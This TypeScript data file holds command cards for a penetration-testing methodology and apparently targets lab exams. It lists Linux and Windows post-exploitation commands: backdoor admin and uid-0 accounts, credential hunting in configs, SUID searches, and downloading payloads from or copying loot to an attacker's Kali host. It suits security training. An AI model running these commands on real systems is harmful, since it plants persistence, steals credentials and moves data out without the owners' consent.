import type { Technique } from "./methodology";

export const COMMANDS: Technique[] = [
  {
    id: "cmd-use",
    section: "Commands",
    title: "Shell commands, not a new method",
    look: "You already have a shell. These are the lines for users, files, and copies. They do not replace the Linux or Windows lists. A finding is you can name the one job: make a user, find a file, or move a file, on a host where you already have a shell. find / on a host you have not landed on is noise. These lines do not replace the Linux or Windows lists. A command that needs root will say so by failing.",
    cmd: `# Linux cards, then Windows cards
# <user> and <pass> are placeholders. Drop the angle brackets.
# A command that needs root or Administrators will say so by failing.`,
    alive: "You can name the one job: make a user, find a file, or move a file. That output is the finding. One job, on a shell you have. Open that card.",
    dead: "You are running find / on a host you have not landed on yet. That is not a finding. You are searching a host you cannot see. Land first.",
    next: "The card for that job.",
  },
  {
    id: "cmd-lin-user",
    section: "Commands",
    title: "Linux users",
    look: "You are root. useradd makes an account. usermod -aG sudo makes it an administrator on Debian and Ubuntu. A uid of 0 in /etc/passwd is root even when sudo is not installed. A finding is id showing the new user, and sudo -l working for them, or a passwd line with uid 0 that su accepts. useradd: permission denied means you are not root. That is noise. This card cannot create your foothold. The flag is still read from the shell you already have.",
    cmd: `# a normal user
useradd -m -s /bin/bash <user>
echo '<user>:<pass>' | chpasswd
# administrator, Debian and Ubuntu
usermod -aG sudo <user>
# administrator, RHEL and CentOS
usermod -aG wheel <user>
id <user>
su - <user>
# no sudo group on the box. A second root in passwd.
openssl passwd -1 -salt x '<pass>'
echo '<user>:HASH:0:0::/root:/bin/bash' >> /etc/passwd`,
    alive: "id shows the new user, and sudo -l works for them, or the passwd line has uid 0 and su lands as root. That output is the finding. The account exists and you can su to it. It is a way back, not the proof.",
    dead: "useradd: permission denied. You are not root. This card cannot create your foothold. That is not a finding. Permission denied. You are not root. Do not keep editing passwd.",
    next: "Use the account to keep a login. The flag is still read from the shell you already have.",
  },
  {
    id: "cmd-lin-find",
    section: "Commands",
    title: "Linux find files and permissions",
    look: "find walks the disk. -name is the filename. -perm is the mode. -writable is writable by you. Send the errors away or the list is unreadable. head stops a search of the whole disk from filling the shell. A finding is a path you can open, or a permission that matches a privilege-escalation card. Permission denied on every line because you forgot 2>/dev/null, or hits only in /proc and /sys, is noise. ls -la the one path. Then the matching card. head so you read the hits.",
    cmd: `# name. -iname ignores case.
find / -name proof.txt 2>/dev/null
find / -iname '*.conf' 2>/dev/null
# a few trees, not the whole disk
find /home /opt /var/www /root -type f -name '*.php' 2>/dev/null
# SUID
find / -perm -4000 -type f 2>/dev/null
# world-writable files, and directories you can write
find / -perm -o+w -type f 2>/dev/null | head
find / -perm -o+w -type d 2>/dev/null | head
# files you can write
find /opt /var/www /etc -writable -type f 2>/dev/null | head
# bigger than 10 megabytes
find / -type f -size +10M 2>/dev/null | head`,
    alive: "A path you can open, or a permission that matches a privilege-escalation card. That output is the finding. One path. Open it or match it to a privesc card.",
    dead: "find: /: Permission denied on every line and you forgot 2>/dev/null. Or the only hits are /proc and /sys. That is not a finding. Only /proc and /sys, or a flood of errors. Narrow the search. Do not scroll the whole disk.",
    next: "ls -la the one path. Then the card that matches the permission.",
  },
  {
    id: "cmd-lin-grep",
    section: "Commands",
    title: "Linux find text inside files",
    look: "grep searches contents. find searches names. -R is recursive, -I skips binary files, -n prints the line number, -l prints only the filename. A finding is a password, a key, or a connection string in a file you can read. The word password inside a manual or a locale file is noise. Try the secret on the service it belongs to. Do not grep /.",
    cmd: `grep -RIn --exclude-dir=proc --exclude-dir=sys 'password' /home /opt /var/www 2>/dev/null | head
# filenames only
grep -RIl 'password' /var/www 2>/dev/null
# one file
grep -n 'password' /var/www/html/config.php
# a fixed string, so dots are not wildcards
grep -RInF 'password=' /opt 2>/dev/null | head`,
    alive: "A line with a password, a key, or a connection string, in a file you can read. That output is the finding. A secret in a config. One login, then the password card.",
    dead: "The word password inside a manual page or a locale file. That is not a credential. That is not a finding. Documentation hit the word password. Read the path before you believe it.",
    next: "Try that secret on the service it belongs to, then the password card.",
  },
  {
    id: "cmd-lin-xfer",
    section: "Commands",
    title: "Linux copy files",
    look: "The target downloads from Kali when it can route to you. Kali downloads from the target when you can route to it. scp needs a login. base64 is the fallback when neither side can listen. A finding is file and ls -l agreeing on both sides, the size matching, and file not saying HTML. curl hanging means the target cannot see your VPN address. That is noise. Use the tunnel or base64 through the shell you already have. chmod +x only if you are about to run it.",
    cmd: `# Kali, from the folder that holds the file
python3 -m http.server 80
# target downloads
curl -o /tmp/file http://<KALI>/file
wget -O /tmp/file http://<KALI>/file
# target serves, Kali downloads
python3 -m http.server 8080
curl -o file http://<target>:8080/file
# SSH already works
scp file <user>@<target>:/tmp/file
scp <user>@<target>:/root/proof.txt .
# pack a directory first
tar czf /tmp/loot.tgz /home/<user>
# no HTTP and no SSH. On the side that has the file:
base64 /tmp/file
# on the other side, paste, then:
base64 -d > /tmp/file
file /tmp/file
ls -l /tmp/file`,
    alive: "file and ls -l on both sides agree. The size matches. file does not say HTML. That output is the finding. The copy is the real file. Compare size before you run it.",
    dead: "curl hangs. The target cannot see your VPN address. Use the tunnel, or base64 through the shell you already have. That is not a finding. The transfer hung or the file is HTML. Do not execute it.",
    next: "chmod +x only if you are about to run it. Compare the size before you do.",
  },
  {
    id: "cmd-win-user",
    section: "Commands",
    title: "Windows users",
    look: "You are a local administrator, or you are SYSTEM. net user creates the account. net localgroup puts it in Administrators. Adding a domain admin is only after you already are one. A finding is The command completed successfully, and net user showing the account in Administrators. Access is denied means this shell is not an administrator. That is noise. A Potato or a service change comes first. Adding a domain admin is only after you already are one. Read the flag from the shell you already have.",
    cmd: `net user <user> "<pass>" /add
net localgroup administrators <user> /add
net localgroup "Remote Desktop Users" <user> /add
net user <user>
# already domain admin, and you want a domain account
net user <user> "<pass>" /add /domain
net group "Domain Admins" <user> /add /domain`,
    alive: "The command completed successfully, and net user prints the account in Administrators. That output is the finding. The account is a local admin. It is a way back in.",
    dead: "Access is denied. This shell is not an administrator. A Potato or a service change comes first. That is not a finding. Access is denied. Do not keep running net user /add.",
    next: "The new account is a way back in. Read the flag from the shell you already have.",
  },
  {
    id: "cmd-win-find",
    section: "Commands",
    title: "Windows find files and permissions",
    look: "dir /s /b walks and prints full paths. where /r starts at a folder. icacls prints who can change a file. (F) and (M) are the letters that matter. A finding is a path that exists, or icacls showing (F) or (M) for your user, Everyone, or Users. File Not Found on the known paths is noise. A search of all of C:\\ is the last resort, not the first. type the file, or the service card if the ACL is the bug.",
    cmd: `dir /s /b C:\\Users\\*\\Desktop\\proof.txt C:\\Users\\*\\Desktop\\local.txt 2>nul
dir /s /b C:\\inetpub\\*.config C:\\Windows\\Panther\\unattend.xml 2>nul
where /r C:\\Users proof.txt
icacls "C:\\Program Files\\Vendor"
icacls "C:\\Program Files\\Vendor\\svc.exe"`,
    alive: "A path that exists, or icacls shows (F) or (M) for your user, Everyone, or Users. That output is the finding. A file or an ACL you can use. type it or replace the binary.",
    dead: "File Not Found on the known paths. A search of all of C:\\ is the last resort, not the first. That is not a finding. The known paths are missing. Do not walk the whole drive yet.",
    next: "type the file, or the service card if the ACL is the bug.",
  },
  {
    id: "cmd-win-grep",
    section: "Commands",
    title: "Windows find text inside files",
    look: "findstr searches contents. /s walks subfolders. /i ignores case. /n prints the line number. Point it at extensions, not at C:\\. A finding is a line with a password or a connection string. findstr hitting license text and sample xml is noise. Read the path before you believe it. One login with that secret. Point findstr at extensions, not at C:\\.",
    cmd: `findstr /s /i /n "password" C:\\Users\\*.txt C:\\Users\\*.xml C:\\Users\\*.config C:\\inetpub\\*.config
findstr /s /i /n "Password" C:\\Windows\\Panther\\*.xml
# PowerShell, when the tree is one folder
powershell -c "Get-ChildItem -Path C:\\Users -Recurse -Include *.txt,*.xml,*.config -ErrorAction SilentlyContinue | Select-String -Pattern 'password' | Select-Object -First 20"`,
    alive: "A line with a password or a connection string. That output is the finding. A real secret. One login, then the password card.",
    dead: "findstr hits license text and sample xml. Read the path before you believe it. That is not a finding. License text. Do not treat every password hit as a credential.",
    next: "One login with that secret. Then the password card.",
  },
  {
    id: "cmd-win-xfer",
    section: "Commands",
    title: "Windows copy files",
    look: "The Windows host downloads from Kali with certutil or PowerShell. evil-winrm has upload and download inside that shell. smbclient writes to C$ when you are already an admin. base64 is the fallback. A finding is a size on the target that matches Kali, and the file does not start with <html. 0 bytes, or an HTML page, is noise. The URL was a preview, or the host cannot reach Kali. A 441-byte file is the download page. An exe is only useful if this host will run an exe.",
    cmd: `# Kali
python3 -m http.server 80
# target downloads
certutil -urlcache -split -f http://<KALI>/file.exe C:\\Users\\Public\\file.exe
powershell -c "Invoke-WebRequest -Uri http://<KALI>/file.exe -OutFile C:\\Users\\Public\\file.exe"
# older PowerShell
powershell -c "(New-Object Net.WebClient).DownloadFile('http://<KALI>/file.exe','C:\\Users\\Public\\file.exe')"
# inside evil-winrm, not in cmd
# upload file.exe C:\\Users\\Public\\file.exe
# download C:\\Users\\Administrator\\Desktop\\proof.txt
# Kali, you are admin
smbclient //<target>/C$ -U '<user>%<pass>' -c 'put file.exe Users\\Public\\file.exe'
smbclient //<target>/C$ -U '<user>%<pass>' -c 'get Users\\Administrator\\Desktop\\proof.txt'
# no route. On the side that has the file:
certutil -encode C:\\Users\\Public\\file.exe C:\\Users\\Public\\file.b64
# other side
certutil -decode file.b64 C:\\Users\\Public\\file.exe
certutil -hashfile C:\\Users\\Public\\file.exe MD5`,
    alive: "The size on the target matches the size on Kali, and the file does not start with <html. That output is the finding. Sizes match and the file is not HTML. Then run it if it is a real PE.",
    dead: "certutil returns 0 bytes or an HTML page. The URL was a GitHub preview, or the host cannot reach Kali. That is not a finding. HTML or zero bytes. Fix the URL. Do not execute it.",
    next: "file.exe is only useful if this host will run an exe. A 441-byte file is the download page.",
  },
];
